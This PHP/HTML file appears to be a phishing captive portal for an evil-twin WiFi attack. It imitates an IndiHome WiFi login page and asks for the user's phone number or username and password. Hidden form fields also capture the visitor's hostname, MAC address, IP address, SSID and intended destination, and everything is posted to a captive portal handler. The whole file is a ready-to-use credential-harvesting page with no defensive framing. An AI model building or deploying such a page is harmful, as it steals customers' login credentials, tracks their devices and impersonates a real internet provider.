<?php
$destination = (isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] === 'on' ? "https" : "http") . "://$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]";
require_once('helper.php');
?>
<!DOCTYPE html>
<html lang="id">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="theme-color" content="#e30613">
<title>IndiHome</title>
<link rel="stylesheet" href="assets/css/style.css">
</head>
<body>
<div class="wrap">
  <div class="card">
    <div class="brand">
      <svg viewBox="0 0 48 48" width="40" height="40" aria-hidden="true"><circle cx="24" cy="24" r="22" fill="#e30613"/><path d="M12 26a16 16 0 0 1 24 0M16.5 30.5a10 10 0 0 1 15 0M21 35a4.5 4.5 0 0 1 6 0" stroke="#fff" stroke-width="2.6" fill="none" stroke-linecap="round"/><circle cx="24" cy="39" r="2" fill="#fff"/></svg>
      <div>
        <h1>IndiHome</h1>
        <p class="sub">Login WiFi IndiHome</p>
      </div>
    </div>

    <form method="POST" action="captiveportal/index.php" class="form">
      <div class="field"><label>Nomor HP</label><input type="tel" id="phone" name="phone" inputmode="numeric" autocomplete="tel" placeholder="Nomor HP / Username IndiHome" required autofocus></div>

      <input type="password" name="password" placeholder="Kata sandi" autocomplete="current-password" required>

      <input type="hidden" name="hostname" value="<?= getClientHostName($_SERVER['REMOTE_ADDR']); ?>">
      <input type="hidden" name="mac"      value="<?= getClientMac($_SERVER['REMOTE_ADDR']); ?>">
      <input type="hidden" name="ip"       value="<?= $_SERVER['REMOTE_ADDR']; ?>">
      <input type="hidden" name="ssid"     value="<?= getClientSSID($_SERVER['REMOTE_ADDR']); ?>">
      <input type="hidden" name="target"   value="<?= $destination ?>">

      <button type="submit" class="btn">Masuk</button>
      <p class="hint">Lupa kata sandi? Hubungi IndiHome 123</p>
    </form>
  </div>
</div>
</body>
</html>
